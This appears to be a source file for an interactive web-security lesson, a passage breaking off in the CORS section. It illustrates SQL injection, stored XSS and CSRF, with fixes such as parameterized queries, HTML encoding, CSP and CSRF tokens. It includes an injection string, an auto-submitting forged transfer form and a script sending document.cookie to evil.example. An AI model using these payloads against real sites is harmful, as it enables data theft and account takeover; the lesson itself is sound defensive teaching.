import { defineLesson } from '@/content/types';
import type { DiagramNode } from '@/engine/diagram/types';

/* ---------- Diagram 1: SQL injection ---------- */

const qAsha: DiagramNode = {
  id: 'asha',
  label: 'Asha',
  sublabel: 'user 42',
  kind: 'browser',
  x: 100,
  y: 90,
  w: 130,
  info: 'A normal customer, logged in as user 42. She filters her own orders by status.',
};

const qMallory: DiagramNode = {
  id: 'mallory',
  label: 'Mallory',
  sublabel: 'attacker, user 77',
  kind: 'browser',
  x: 100,
  y: 250,
  w: 160,
  info: 'An attacker with an ordinary account (user 77). She types SQL into the status filter instead of a normal value.',
};

const qApp: DiagramNode = {
  id: 'app',
  label: 'Shop server',
  kind: 'server',
  x: 390,
  y: 170,
  w: 150,
  info: 'Takes the user ID from the verified session and the status from the URL, builds an SQL query and sends it to the database.',
};

const qDb: DiagramNode = {
  id: 'db',
  label: 'Database',
  sublabel: 'orders table',
  kind: 'database',
  x: 670,
  y: 170,
  w: 150,
  info: 'Holds every customer’s orders in one table. It runs whatever SQL text it receives, so it can’t tell your code from text an attacker slipped in.',
};

/* ---------- Diagram 2: stored XSS ---------- */

const xMallory: DiagramNode = {
  id: 'mallory',
  label: 'Mallory',
  sublabel: 'attacker',
  kind: 'browser',
  x: 100,
  y: 80,
  w: 150,
  info: 'The attacker. She posts a product review that contains a script instead of plain text.',
};

const xRohan: DiagramNode = {
  id: 'rohan',
  label: 'Rohan’s browser',
  sublabel: 'logged in',
  kind: 'browser',
  x: 100,
  y: 300,
  w: 160,
  info: 'A logged-in customer who simply opens a product page. He does nothing wrong.',
};

const xApp: DiagramNode = {
  id: 'app',
  label: 'Shop server',
  sublabel: 'shop.example.com',
  kind: 'server',
  x: 390,
  y: 190,
  w: 160,
  info: 'Stores reviews and builds product pages as HTML. Whether it encodes user text when it puts it in the page decides whether this attack works.',
};

const xDb: DiagramNode = {
  id: 'db',
  label: 'Database',
  sublabel: 'reviews',
  kind: 'database',
  x: 660,
  y: 190,
  w: 150,
  info: 'Stores each review exactly as it was submitted.',
};

const xEvil: DiagramNode = {
  id: 'evil',
  label: 'evil.example',
  sublabel: 'attacker’s server',
  kind: 'server',
  x: 390,
  y: 340,
  w: 170,
  info: 'A server the attacker controls. It collects whatever the injected script sends it.',
};

/* ---------- Diagram 3: CSRF ---------- */

const cRohan: DiagramNode = {
  id: 'rohan',
  label: 'Rohan’s browser',
  kind: 'browser',
  x: 110,
  y: 180,
  w: 160,
  info: 'Rohan is logged in to his bank in one tab. In another tab he opens a page he found through a link.',
};

const cBank: DiagramNode = {
  id: 'bank',
  label: 'bank.example',
  sublabel: 'the bank’s server',
  kind: 'server',
  x: 620,
  y: 90,
  w: 170,
  info: 'The bank’s web app. It identifies users by a session cookie and has a form for moving money.',
};

const cEvil: DiagramNode = {
  id: 'evil',
  label: 'evil.example',
  sublabel: 'attacker’s site',
  kind: 'server',
  x: 620,
  y: 280,
  w: 170,
  info: 'A web page the attacker controls. It can’t read anything from the bank, but it can make Rohan’s browser send requests there.',
};

/* ---------- Diagram 4: CORS preflight ---------- */

const rApp: DiagramNode = {
  id: 'app',
  label: 'app.example.com',
  sublabel: 'page + its script',
  kind: 'browser',
  x: 150,
  y: 110,
  w: 190,
  info: 'The company’s own frontend, open in a browser tab. Its script calls the API, which lives on a different origin.',
};

const rEvil: DiagramNode = {
  id: 'evil',
  label: 'evil.example',
  sublabel: 'page + its script',
  kind: 'browser',
  x: 150,
  y: 270,
  w: 190,
  info: 'A malicious page open in another tab of the same browser. Its script tries the same API call.',
};

const rApi: DiagramNode = {
  id: 'api',
  label: 'api.example.com',
  sublabel: 'API server',
  kind: 'server',
  x: 620,
  y: 190,
  w: 190,
  info: 'The API. It keeps a short allowlist of origins whose pages may read its responses, and answers preflight requests with CORS headers.',
};

/* ---------- Diagram 5: SSRF ---------- */

const sClient: DiagramNode = {
  id: 'client',
  label: 'Client',
  sublabel: 'user or attacker',
  kind: 'browser',
  x: 90,
  y: 230,
  w: 150,
  info: 'Anyone using the chat app. Normal users paste news links; an attacker pastes internal addresses.',
};

const sApp: DiagramNode = {
  id: 'app',
  label: 'Chat server',
  sublabel: 'link previews',
  kind: 'server',
  x: 340,
  y: 230,
  w: 150,
  info: 'Fetches any URL a user pastes, to show a title and image preview. It runs on a cloud VM inside the private network.',
};

const sPublic: DiagramNode = {
  id: 'public',
  label: 'Public website',
  sublabel: 'news.example.org',
  kind: 'internet',
  x: 640,
  y: 80,
  w: 170,
  info: 'An ordinary public page. Fetching this is what the feature was built for.',
};

const sAdmin: DiagramNode = {
  id: 'admin',
  label: 'Admin API',
  sublabel: '10.0.3.7, no login',
  kind: 'service',
  x: 640,
  y: 220,
  w: 180,
  info: 'An internal tool with no login, because "only internal machines can reach it". The chat server is an internal machine.',
};

const sMeta: DiagramNode = {
  id: 'meta',
  label: 'Metadata service',
  sublabel: '169.254.169.254',
  kind: 'service',
  x: 640,
  y: 340,
  w: 180,
  info: 'A service the cloud provider offers to every VM at a fixed internal address. It tells the VM about itself, including temporary credentials for the cloud role assigned to it.',
};

const vulnerableCode = `const sql =
  "SELECT id, total FROM orders " +
  "WHERE user_id = " + session.userId +
  " AND status = '" + req.query.status + "'";
await db.query(sql);`;

const safeCode = `await db.query(
  "SELECT id, total FROM orders " +
  "WHERE user_id = $1 AND status = $2",
  [session.userId, req.query.status]
);`;

const injectedSql = `SELECT id, total FROM orders
WHERE user_id = 77 AND status = 'x' OR '1'='1'

AND is applied before OR, so this means:
(user_id = 77 AND status = 'x') OR '1'='1'

'1'='1' is true for every row.`;

const xssPost = `POST /products/17/reviews HTTP/1.1
Host: shop.example.com

text (decoded):
Great mug.
<script>
  fetch('https://evil.example/c?' + document.cookie)
</script>`;

const xssPage = `HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8

<h2>Reviews</h2>
<p>Great mug.
<script>
  fetch('https://evil.example/c?' + document.cookie)
</script></p>`;

const xssEncoded = `<h2>Reviews</h2>
<p>Great mug.
&lt;script&gt;
  fetch(&#39;https://evil.example/c?&#39; + document.cookie)
&lt;/script&gt;</p>`;

const csrfForm = `<form action="https://bank.example/transfer"
      method="POST" id="f">
  <input type="hidden" name="to" value="mallory">
  <input type="hidden" name="amount" value="5000">
</form>
<script>document.getElementById('f').submit()</script>`;

const corsFetch = `// script running on https://app.example.com
fetch('https://api.example.com/orders/7', {
  method: 'PUT',
  credentials: 'include',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ status: 'cancelled' }),
});`;

const corsMisconfig = `// Dangerous: trusts every origin, with cookies
res.setHeader('Access-Control-Allow-Origin', req.headers.origin);
res.setHeader('Access-Control-Allow-Credentials', 'true');

// Safer: an explicit allowlist of exact origins
const ALLOWED = new Set(['https://app.example.com']);
const origin = req.headers.origin;
if (origin && ALLOWED.has(origin)) {
  res.setHeader('Access-Control-Allow-Origin', origin);
  res.setHeader('Access-Control-Allow-Credentials', 'true');
}
res.setHeader('Vary', 'Origin'); // caches must not mix answers`;

const secretsCode = `// Bad: the key is in the repository forever, readable by
// anyone who can see the code or any old copy of it
const payments = new PaymentsClient({ apiKey: 'live_8f2c41d9e7…' });

// Better: the platform injects it at runtime from a secret manager
const payments = new PaymentsClient({ apiKey: process.env.PAYMENTS_API_KEY });`;

export default defineLesson({
  blocks: [
    {
      kind: 'text',
      text: 'Asha buys hand-painted mugs from a small online shop. Its login is solid: as in [Authentication and authorization](lesson:authentication-and-authorization), every request comes from a known user who’s allowed to make it.\n\nThen Mallory signs up. She types a strange status into the order filter and gets back every customer’s orders. She posts a review that runs a script in the browser of everyone who reads it. Elsewhere, she builds a page that makes Rohan’s browser move ₹5,000 out of his bank account while he reads it. She never needed anyone’s password.\n\nEach attack worked because a system trusted something it shouldn’t have: text typed into a box, a review, a request that arrived with a valid cookie. Let’s take the attacks one at a time, each with its fix.',
    },
    {
      kind: 'callout',
      tone: 'analogy',
      title: 'A building with a lock on every door',
      text: 'Think of a big apartment building. A guard checks ID at the gate. Every flat still has its own lock, because one day someone will slip past the gate. And a visitor, even a trusted plumber, is taken to one flat. Nobody hands them the master key.\n\nWeb security works the same way, and the three rules below map onto that building.',
    },
    {
      kind: 'terms',
      items: [
        { term: 'Untrusted input', meaning: 'Any data from outside your code’s control: form fields, URLs, headers, cookies, uploaded files, webhooks, and anything stored earlier that came from those.' },
        { term: 'Injection', meaning: 'An attack where input ends up treated as code or commands, for example as part of an SQL query.' },
        { term: 'Cross-site scripting (XSS)', meaning: 'Getting an attacker’s script to run inside your site’s pages in another user’s browser.' },
        { term: 'Cross-site request forgery (CSRF)', meaning: 'Tricking a logged-in user’s browser into sending a request to your site that the user never intended.' },
        { term: 'CORS', meaning: 'Cross-Origin Resource Sharing: response headers a server sends to let pages from other origins read its responses.' },
        { term: 'SSRF', meaning: 'Server-side request forgery: tricking your server into sending a request to an address the attacker chooses, usually an internal one.' },
        { term: 'Secret', meaning: 'A value that grants access, such as a password, API key, private key or database credential.' },
      ],
    },
    { kind: 'heading', text: 'The security mindset' },
    {
      kind: 'list',
      items: [
        '**Never trust input: the ID check at the gate.** Anything from outside your code can be crafted by an attacker, including fields your own frontend fills in. Check input when it arrives, and handle it safely wherever you use it.',
        '**Defense in depth: a lock on every door.** Assume any single defense will fail one day. Stack independent layers, so that one bug doesn’t become a breach.',
        '**Least privilege: no master key for visitors.** Give every user, service, database account and key only the access it needs. You met this idea in [Authentication and authorization](lesson:authentication-and-authorization). When an attack does succeed, it can then do less damage.',
      ],
    },
    { kind: 'heading', text: 'SQL injection' },
    {
      kind: 'text',
      text: 'Back to Asha’s orders page. She picks "shipped" in a filter, and the URL ends in `?status=shipped`. The server glues that status straight into its SQL text, the query language from [Databases: SQL vs NoSQL](lesson:databases-sql-vs-nosql).\n\nWhat if the status isn’t a status at all? When a program builds a command by gluing text together, and part of the text comes from a user, whatever runs the command can’t tell your code apart from the user’s text. That’s **injection**, and SQL injection is the classic case.',
    },
    {
      kind: 'diagram',
      diagram: {
        title: 'One filter, two kinds of input',
        width: 800,
        height: 330,
        nodes: [qAsha, qMallory, qApp, qDb],
        edges: [
          { id: 'a-app', from: 'asha', to: 'app' },
          { id: 'm-app', from: 'mallory', to: 'app' },
          { id: 'app-db', from: 'app', to: 'db' },
        ],
        steps: [
          {
            title: 'Asha filters her orders',
            caption: 'Asha asks for her shipped orders. The server builds the SQL by joining strings: its own text, her user ID from the session, and the status from the URL. Watch the same code handle a normal value, then an attacker’s.',
            focus: ['asha', 'app'],
            activeEdges: ['a-app'],
            packets: [{ path: ['asha', 'app'], label: '?status=shipped' }],
            inspect: [
              { label: 'Server code (vulnerable)', content: vulnerableCode },
              { label: 'SQL that runs', content: 'SELECT id, total FROM orders\nWHERE user_id = 42 AND status = \'shipped\'' },
            ],
          },
          {
            title: 'The query works as intended',
            caption: 'The database returns Asha’s two shipped orders, ₹380 and ₹125, and she sees them. With normal input, the bug is invisible. That’s why it survives testing.',
            focus: ['asha', 'app', 'db'],
            activeEdges: ['app-db', 'a-app'],
            nodeState: { db: { tone: 'ok', badge: '2 rows' } },
            packets: [
              { path: ['app', 'db'], label: 'SELECT …' },
              { path: ['db', 'app'], label: '2 rows', tone: 'data', delay: 1 },
              { path: ['app', 'asha'], label: '200 OK, 2 orders', tone: 'response', delay: 2 },
            ],
            inspect: [{ label: 'Rows returned', content: 'id     total    (user 42 only)\n1017   380.00\n1093   125.00' }],
          },
          {
            title: 'Mallory sends SQL as the status',
            caption: 'Mallory edits the URL. Instead of a status, she sends text that closes the quote and adds a condition of her own.',
            focus: ['mallory', 'app'],
            activeEdges: ['m-app'],
            nodeState: { mallory: { tone: 'warn', badge: 'crafted input' } },
            packets: [{ path: ['mallory', 'app'], label: '?status=x\' OR …' }],
            inspect: [
              {
                label: 'HTTP request',
                content: 'GET /orders?status=x%27%20OR%20%271%27%3D%271 HTTP/1.1\nHost: shop.example.com\n\nstatus, decoded:  x\' OR \'1\'=\'1',
              },
            ],
          },
          {
            title: 'Her text becomes part of the query',
            caption: 'The server glues her text in like any other. Her quote mark ends the string early, and the rest becomes SQL. The condition is now true for every row in the table.',
            focus: ['app'],
            nodeState: { app: { tone: 'error', badge: 'query changed' } },
            inspect: [{ label: 'SQL that runs', content: injectedSql }],
          },
          {
            title: 'The database returns every order',
            caption: 'The database does exactly what the SQL says. It returns every order of every customer, not just user 77’s.',
            focus: ['app', 'db'],
            activeEdges: ['app-db'],
            nodeState: { db: { tone: 'error', badge: 'all rows' } },
            packets: [
              { path: ['app', 'db'], label: 'SELECT …', tone: 'error' },
              { path: ['db', 'app'], label: 'every order', tone: 'error', delay: 1 },
            ],
          },
          {
            title: 'Other customers’ data leaks',
            caption: 'The server sends the rows to Mallory. With more work, the same bug can read other tables such as `users`, or change and delete data. The exact damage depends on what the database account may do.',
            focus: ['mallory', 'app'],
            activeEdges: ['m-app'],
            nodeState: { mallory: { tone: 'error', badge: 'data leaked' } },
            packets: [{ path: ['app', 'mallory'], label: 'everyone’s orders', tone: 'error' }],
          },
          {
            title: 'The fix: a parameterized query',
            caption: 'Now the server sends the SQL text and the values separately. `$1` and `$2` are placeholders (PostgreSQL style; MySQL uses `?`). The database parses the SQL first, then fills in the values as plain data.',
            focus: ['mallory', 'app', 'db'],
            activeEdges: ['m-app', 'app-db'],
            nodeState: { app: { tone: 'ok', badge: 'parameterized' } },
            packets: [
              { path: ['mallory', 'app'], label: '?status=x\' OR …' },
              { path: ['app', 'db'], label: 'SQL + values', delay: 1 },
            ],
            inspect: [
              { label: 'Server code (safe)', content: safeCode },
              { label: 'What the database receives', content: 'query:   … WHERE user_id = $1 AND status = $2\nvalues:  $1 = 77\n         $2 = "x\' OR \'1\'=\'1"   (just text)' },
            ],
          },
          {
            title: 'The attack is just a strange status',
            caption: 'No order has the status `x\' OR \'1\'=\'1`, so the database finds nothing, and Mallory gets an empty list. Her input never had a chance to become code.',
            focus: ['mallory', 'app', 'db'],
            activeEdges: ['m-app', 'app-db'],
            nodeState: { db: { tone: 'ok', badge: '0 rows' }, mallory: { badge: 'empty list' } },
            packets: [
              { path: ['db', 'app'], label: '0 rows', tone: 'data' },
              { path: ['app', 'mallory'], label: '200 OK []', tone: 'response', delay: 1 },
            ],
          },
        ],
      },
    },
    {
      kind: 'list',
      items: [
        '**Use parameters for every value.** ORMs and query builders, libraries that write SQL for you, do this automatically, as long as you don’t hand them raw SQL strings built from input.',
        '**Some parts of SQL can’t be parameters**: table names, column names and keywords like `ASC` or `DESC`. Pick these from a fixed allowlist in your code and reject anything else.',
        '**Give the app’s database account least privilege.** OWASP, a nonprofit that publishes widely used web security guidance, puts it bluntly: "DO NOT ASSIGN DBA OR ADMIN TYPE ACCESS TO YOUR APPLICATION ACCOUNTS."',
        '**Validate input as a second layer.** If status must be `shipped`, `pending` or `cancelled`, reject anything else. Validation helps, but it doesn’t replace parameters.',
        '**The same flaw appears wherever text becomes a command**: shell commands, NoSQL query objects, file paths, and HTML pages, which is the next attack.',
      ],
    },
    {
      kind: 'text',
      text: '**Send the SQL and the values separately, and user text can only ever be data.**',
    },
    { kind: 'heading', text: 'The browser’s main rule: same origin' },
    {
      kind: 'text',
      text: 'The next three attacks happen in the user’s browser, so you need the browser’s main security rule first. An **origin** is the scheme, host and port of a URL taken together.\n\nThe **same-origin policy** says that a script on a page from one origin can’t read data from another origin. It can’t read another site’s pages, its responses, or its stored data. Without this rule, any page you visit could read your email open in another tab.\n\nHere’s the part that surprises people: the policy limits **reading**, not **sending**. In the building, a visitor can ring any flat’s bell, but can’t walk in and read the mail. A page can still make the browser send many requests to other origins. It can submit a form, load an image, or make a simple `fetch` call. The browser sends them and only hides the response from the script.\n\nCookies follow older rules based on the domain. They go along with requests to their site no matter which page started the request, unless the cookie’s `SameSite` attribute, or the browser’s default for it, says otherwise.',
    },
    {
      kind: 'table',
      caption: 'Which URLs share an origin with https://app.example.com? (The default port for HTTPS is 443.)',
      columns: ['URL', 'Same origin?', 'Why'],
      rows: [
        ['`https://app.example.com/orders`', 'Yes', 'Only the path differs'],
        ['`http://app.example.com`', 'No', 'Different scheme'],
        ['`https://app.example.com:8443`', 'No', 'Different port'],
        ['`https://api.example.com`', 'No', 'Different host'],
        ['`https://evil.example`', 'No', 'Different host'],
      ],
    },
    { kind: 'heading', text: 'Cross-site scripting (XSS)' },
    {
      kind: 'text',
      text: 'Mallory’s next move needs no SQL. She wants her own JavaScript to run on the shop’s pages, inside other people’s browsers. That’s **cross-site scripting** (XSS). The browser believes the script came from the shop’s origin, so the same-origin policy doesn’t help: the script can read the page, read any cookie that scripts may access, and send requests as the user.\n\nThe most damaging kind is **stored XSS**. The script is saved in your database and served to everyone who views a page. Here, it hides in a product review.',
    },
    {
      kind: 'diagram',
      diagram: {
        title: 'Stored XSS through a product review',
        width: 800,
        height: 400,
        nodes: [xMallory, xRohan, xApp, xDb, xEvil],
        edges: [
          { id: 'm-app', from: 'mallory', to: 'app' },
          { id: 'app-db', from: 'app', to: 'db' },
          { id: 'b-app', from: 'rohan', to: 'app' },
          { id: 'b-evil', from: 'rohan', to: 'evil' },
        ],
        steps: [
          {
            title: 'Mallory posts a review with a script in it',
            caption: 'The review form expects plain text. Mallory submits text that contains an HTML `<script>` element.',
            focus: ['mallory', 'app'],
            activeEdges: ['m-app'],
            nodeState: { mallory: { tone: 'warn', badge: 'crafted input' } },
            packets: [{ path: ['mallory', 'app'], label: 'POST review' }],
            inspect: [{ label: 'HTTP request', content: xssPost }],
          },
          {
            title: 'The server stores it as it is',
            caption: 'The server saves the review and tells Mallory it’s posted. Storing the text unchanged is fine on its own. The danger comes later, when the text is placed into a page.',
            focus: ['mallory', 'app', 'db'],
            activeEdges: ['app-db', 'm-app'],
            packets: [
              { path: ['app', 'db'], label: 'INSERT review', tone: 'data' },
              { path: ['app', 'mallory'], label: '201 Created', tone: 'response', delay: 1 },
            ],
            inspect: [{ label: 'Row stored', content: 'product_id: 17\nauthor_id:  77\ntext:       Great mug.\n            <script>fetch(…)</script>' }],
          },
          {
            title: 'Rohan opens the product page',
            caption: 'Later, Rohan views product 17. His browser sends his session cookie, as usual. In this vulnerable app the cookie is missing the `HttpOnly` attribute, so scripts on the page can read it.',
            focus: ['rohan', 'app'],
            activeEdges: ['b-app'],
            packets: [{ path: ['rohan', 'app'], label: 'GET /products/17' }],
            inspect: [{ label: 'HTTP request', content: 'GET /products/17 HTTP/1.1\nHost: shop.example.com\nCookie: session=Vt3mQ8xL2pR7kW9z' }],
          },
          {
            title: 'The server loads the reviews',
            caption: 'The server fetches the reviews for product 17 from the database, including Mallory’s.',
            focus: ['app', 'db'],
            activeEdges: ['app-db'],
            packets: [
              { path: ['app', 'db'], label: 'SELECT reviews' },
              { path: ['db', 'app'], label: '3 rows', tone: 'data', delay: 1 },
            ],
          },
          {
            title: 'The review is pasted into the HTML raw',
            caption: 'The server inserts each review into the page exactly as stored. To the browser, Mallory’s `<script>` element now looks like part of the shop’s own page.',
            focus: ['rohan', 'app'],
            activeEdges: ['b-app'],
            nodeState: { app: { tone: 'error', badge: 'no encoding' } },
            packets: [{ path: ['app', 'rohan'], label: '200 OK (HTML)', tone: 'response' }],
            inspect: [{ label: 'HTML response', content: xssPage }],
          },
          {
            title: 'The script runs as the shop',
            caption: 'Rohan’s browser runs the script with the full power of `shop.example.com`. Here it sends his session cookie to the attacker’s server. Mallory can now use the cookie to act as Rohan.',
            focus: ['rohan', 'evil'],
            activeEdges: ['b-evil'],
            nodeState: { rohan: { tone: 'error', badge: 'script ran' }, evil: { tone: 'error', badge: 'cookie stolen' } },
            packets: [{ path: ['rohan', 'evil'], label: 'session cookie', tone: 'error' }],
            inspect: [{ label: 'Request the script sends', content: 'GET /c?session=Vt3mQ8xL2pR7kW9z HTTP/1.1\nHost: evil.example' }],
          },
          {
            title: 'The fix: encode output for HTML',
            caption: 'Fix it where text enters the page. Characters with special meaning in HTML are encoded: `<` becomes `&lt;` and `\'` becomes `&#39;`. The browser now shows the review as harmless text. Most template engines, and frameworks such as React, do this by default.',
            focus: ['rohan', 'app'],
            activeEdges: ['b-app'],
            nodeState: { app: { tone: 'ok', badge: 'encoded' }, rohan: { tone: 'ok', badge: 'shows text' } },
            packets: [{ path: ['app', 'rohan'], label: '200 OK (HTML)', tone: 'response' }],
            inspect: [{ label: 'HTML response (encoded)', content: xssEncoded }],
          },
          {
            title: 'Two more layers, in case of a slip',
            caption: 'The page now also comes with a **Content-Security-Policy** (CSP) header, which tells the browser which scripts may run and where the page may connect. This one blocks inline scripts and requests to `evil.example`. `HttpOnly` hides the session cookie from scripts entirely.',
            focus: ['rohan', 'app', 'evil'],
            activeEdges: ['b-app'],
            nodeState: { rohan: { tone: 'ok', badge: 'CSP enforced' }, evil: { badge: 'nothing arrives' } },
            packets: [{ path: ['app', 'rohan'], label: 'HTML + CSP', tone: 'response' }],
            inspect: [
              {
                label: 'Response headers',
                content: 'Content-Security-Policy: default-src \'self\';\n  script-src \'self\'; object-src \'none\'\nSet-Cookie: session=Vt3mQ8xL2pR7kW9z; HttpOnly;\n  Secure; SameSite=Lax; Path=/',
              },
            ],
          },
        ],
      },
    },
    {
      kind: 'text',
      text: 'XSS comes in two other kinds. In **reflected XSS**, the script travels in a link, and the server echoes it straight back into the page. The attacker only has to get the victim to click. In **DOM-based XSS**, the page’s own JavaScript copies untrusted data into the page, for example with `innerHTML`. The DOM is the browser’s live model of the page, which scripts can change. Here the server never sees the script at all.',
    },
    {
      kind: 'list',
      items: [
        '**Encode for the context.** Text inside HTML, inside an HTML attribute, inside JavaScript and inside a URL each needs different encoding. Let your template engine or framework do it.',
        '**Watch for escape hatches.** React’s `dangerouslySetInnerHTML`, the browser’s `innerHTML` property and similar features skip the automatic encoding. OWASP’s cheat sheet names unsanitized `dangerouslySetInnerHTML` as a risky pattern.',
        '**If users may submit rich text, sanitize it.** Run it through a well-tested HTML sanitizer, such as DOMPurify, which keeps safe tags and removes scripts. Don’t write your own filter.',
        '**Treat CSP as a backup.** OWASP says CSP "should not be your primary defense mechanism". It limits the damage when an encoding bug slips through.',
        '**`HttpOnly` limits damage too, but only some.** The script can no longer steal the cookie. While the page is open, though, it can still send requests as the user.',
      ],
    },
    {
      kind: 'code',
      language: 'http',
      caption: 'A strict starting CSP. `default-src \'self\'` allows only your own origin for scripts, images, styles and connections, unless a more specific rule says otherwise. Inline scripts are blocked.',
      code: `Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'self'`,
    },
    {
      kind: 'text',
      text: 'Read it rule by rule. `script-src \'self\'` runs only script files served from your own origin, so Mallory’s inline `<script>` never runs. `object-src \'none\'` blocks old plugin content entirely. `base-uri \'self\'` stops an injected `<base>` tag from quietly pointing the page’s relative links at another site.\n\n**Encode user text where it enters the page, and a script becomes harmless text. CSP is the lock on the next door.**',
    },
    { kind: 'heading', text: 'Cross-site request forgery (CSRF)' },
    {
      kind: 'text',
      text: 'Rohan is logged in to his bank in one tab. In another, he opens a link from a forum. The page looks like an ordinary blog post. Hidden inside it is a form that asks the bank to send ₹5,000 to Mallory.\n\nHow can a page on another site do that? Browsers attach a site’s cookies to requests for that site, even when another site triggered the request. A malicious page can’t read the bank’s pages, but it can make Rohan’s browser **send** a request to the bank, with his cookie attached. The visitor can’t read the mail, but can still ring the bell. You met this attack briefly in the authentication lesson: it’s **cross-site request forgery** (CSRF).\n\nOne more word is needed here. A **site** is broader than an origin. It is the scheme plus the registrable domain, the part you buy from a registrar, such as `example.com`. So `app.example.com` and `api.example.com` are different origins but the same site. The `SameSite` cookie attribute works at this level.',
    },
    {
      kind: 'diagram',
      diagram: {
        title: 'A forged transfer, and two defenses',
        width: 800,
        height: 360,
        nodes: [cRohan, cBank, cEvil],
        edges: [
          { id: 'b-bank', from: 'rohan', to: 'bank' },
          { id: 'b-evil', from: 'rohan', to: 'evil' },
        ],
        steps: [
          {
            title: 'Rohan is logged in to his bank',
            caption: 'Rohan logs in. The bank sets its session cookie with `SameSite=None`, perhaps for an embedded widget. That tells the browser to send the cookie on cross-site requests too. Now watch another site use that cookie.',
            focus: ['rohan', 'bank'],
            activeEdges: ['b-bank'],
            nodeState: { rohan: { badge: 'cookie stored' } },
            packets: [
              { path: ['rohan', 'bank'], label: 'POST /login' },
              { path: ['bank', 'rohan'], label: 'Set-Cookie', tone: 'response', delay: 1 },
            ],
            inspect: [{ label: 'Response header', content: 'Set-Cookie: session=Qm8vT2xR9kL4pW7z; Secure;\n  HttpOnly; SameSite=None; Path=/' }],
          },
          {
            title: 'Rohan opens the attacker’s page',
            caption: 'In another tab, Rohan follows a link to `evil.example`. The page contains a hidden form aimed at the bank, plus one line of script that submits it at once.',
            focus: ['rohan', 'evil'],
            activeEdges: ['b-evil'],
            packets: [
              { path: ['rohan', 'evil'], label: 'GET /' },
              { path: ['evil', 'rohan'], label: 'page + form', tone: 'response', delay: 1 },
            ],
            inspect: [{ label: 'HTML on evil.example', content: csrfForm }],
          },
          {
            title: 'The browser sends the forged request',
            caption: 'The form submits to the bank. The browser attaches Rohan’s bank cookie automatically, as the cookie told it to. The `Origin` header shows the request started on `evil.example`, but only if the server checks it.',
            focus: ['rohan', 'bank'],
            activeEdges: ['b-bank'],
            nodeState: { rohan: { tone: 'warn', badge: 'sent for evil' } },
            packets: [{ path: ['rohan', 'bank'], label: 'POST /transfer', tone: 'error' }],
            inspect: [
              {
                label: 'HTTP request',
                content: 'POST /transfer HTTP/1.1\nHost: bank.example\nOrigin: https://evil.example\nCookie: session=Qm8vT2xR9kL4pW7z\nContent-Type: application/x-www-form-urlencoded\n\nto=mallory&amount=5000',
              },
            ],
          },
          {
            title: 'The bank moves the money',
            caption: 'The bank sees a valid session for Rohan and sends ₹5,000 to Mallory. The attacker never sees the response, and doesn’t need to. The damage happened when the request was processed.',
            focus: ['bank'],
            nodeState: { bank: { tone: 'error', badge: 'transfer done' } },
            packets: [{ path: ['bank', 'rohan'], label: '303 See Other', tone: 'response' }],
          },
          {
            title: 'Defense 1: SameSite cookies',
            caption: 'With `SameSite=Lax`, the browser leaves the cookie off cross-site `POST` requests. The forged request arrives without a session, and the bank refuses it. Rohan’s own form posts from `bank.example` still carry the cookie.',
            focus: ['rohan', 'bank'],
            activeEdges: ['b-bank'],
            nodeState: { bank: { tone: 'ok', badge: 'no session' } },
            packets: [
              { path: ['rohan', 'bank'], label: 'POST /transfer' },
              { path: ['bank', 'rohan'], label: '401', tone: 'error', delay: 1 },
            ],
            inspect: [{ label: 'Forged request now', content: 'POST /transfer HTTP/1.1\nHost: bank.example\nOrigin: https://evil.example\n(no Cookie header)\n\nto=mallory&amount=5000' }],
          },
          {
            title: 'Defense 2: a CSRF token in the real form',
            caption: 'The bank also puts a random **CSRF token**, tied to Rohan’s session, in a hidden field of its own form. Rohan’s real transfers include it, and the bank checks it on every state-changing request.',
            focus: ['rohan', 'bank'],
            activeEdges: ['b-bank'],
            nodeState: { bank: { tone: 'ok', badge: 'token matches' } },
            packets: [
              { path: ['rohan', 'bank'], label: 'POST + token' },
              { path: ['bank', 'rohan'], label: '303 See Other', tone: 'response', delay: 1 },
            ],
            inspect: [{ label: 'The bank’s own form', content: '<form action="/transfer" method="POST">\n  <input type="hidden" name="csrf_token"\n         value="b8Fq2Lw9zR4mT1xK7pV3">\n  …\n</form>' }],
          },
          {
            title: 'The forged form has no valid token',
            caption: 'The attacker’s page can’t read the bank’s pages, because of the same-origin policy. So it can’t learn the token, and its forged request is rejected with `403`.',
            focus: ['rohan', 'bank', 'evil'],
            activeEdges: ['b-bank'],
            nodeState: { bank: { tone: 'ok', badge: 'token missing' }, evil: { badge: 'cannot read it' } },
            packets: [
              { path: ['rohan', 'bank'], label: 'POST /transfer' },
              { path: ['bank', 'rohan'], label: '403 Forbidden', tone: 'error', delay: 1 },
            ],
          },
        ],
      },
    },
    {
      kind: 'list',
      items: [
        '**Set `SameSite=Lax` or `Strict` on session cookies.** OWASP calls this a defense-in-depth control that "does not replace a proper CSRF defense in most deployments".',
        '**Use CSRF tokens** on every state-changing request. Most web frameworks have this built in.',
        '**Check the `Origin` header** on state-changing requests and reject origins you don’t expect.',
        '**Never change state with `GET`.** Links and images trigger `GET` requests from anywhere, and `SameSite=Lax` still sends cookies on top-level `GET` navigations.',
        '**APIs that use `Authorization: Bearer` tokens** instead of cookies aren’t exposed to classic CSRF. The browser never attaches that header on its own.',
        '**XSS beats every CSRF defense.** A script running on your own origin can read the token. OWASP’s cheat sheet warns that XSS can defeat all CSRF mitigation techniques.',
      ],
    },
    {
      kind: 'text',
      text: '**A forged request carries a real cookie, so make every request prove it came from your own page.**',
    },
    { kind: 'heading', text: 'CORS: when another origin should read your API' },
    {
      kind: 'text',
      text: 'Sometimes you **want** another origin to read your responses. Your frontend at `app.example.com` calls your API at `api.example.com`. Those are different origins, so by default the browser hides the API’s responses from the frontend’s script. **CORS** is how the API says, with response headers, which other origins may read them. Think of it as a resident telling the guard, "this visitor may come up and read my mail".\n\nTwo facts about CORS are often misunderstood. First, CORS **relaxes** the same-origin policy. It never adds protection. Second, the browser enforces it to protect the user. Tools like `curl`, scripts and other servers ignore it completely. So CORS never protects your API from anyone. Authentication and authorization do that.\n\nFor requests a plain HTML form couldn’t send, such as a `PUT`, a JSON body or a custom header, the browser asks first. It sends a **preflight**: an `OPTIONS` request describing the real one. Simple requests skip the preflight. These are `GET`, `HEAD`, and `POST` with a form-style content type, and no custom headers. They are sent at once, and the browser decides afterward whether the script may read the response.',
    },
    {
      kind: 'diagram',
      diagram: {
        title: 'A preflight, allowed and refused',
        width: 800,
        height: 360,
        nodes: [rApp, rEvil, rApi],
        edges: [
          { id: 'a-api', from: 'app', to: 'api' },
          { id: 'e-api', from: 'evil', to: 'api' },
        ],
